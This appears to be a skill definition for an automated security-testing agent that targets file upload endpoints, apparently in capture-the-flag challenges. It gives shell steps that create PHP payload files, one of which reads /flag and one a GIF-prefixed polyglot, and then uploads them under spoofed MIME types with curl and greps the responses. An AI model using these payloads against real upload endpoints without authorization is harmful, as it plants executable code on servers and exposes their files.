---
id: gap-web-upload-bypass
name: File upload bypass
description: Probe upload endpoints with double extensions, MIME confusion, and path traversal filenames.
category: web
triggers: [upload, file upload, mime, double extension]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 83
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-browext-clickjacking-ec6263]
references: [skill:web-category-overview, skill:challenge-browext-clickjacking-ec6263]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Upload bypass

## Steps

### 1. Create test files

```bash
printf '<?php echo file_get_contents("/flag"); ?>' > "{workspace}/shell.php"
printf 'GIF89a;<?php echo 7*7; ?>' > "{workspace}/shell.php.gif"
printf 'test' > "{workspace}/shell.php.jpg"
```

### 2. Try filename and MIME variants

```bash
for f in shell.php shell.php.gif shell.php.jpg; do
  echo "== $f"
  curl -sS -D - -o /dev/null --max-time 10 \
    -F "file=@{workspace}/$f;type=image/gif" "{target}" 2>/dev/null | head -8
done
```

### 3. Check for uploaded path

```bash
grep -aiE 'upload|path|url|success|flag' "{workspace}/"*.html 2>/dev/null | head -30
```

## Expected

An accepted executable extension, MIME bypass, or path-traversal filename.
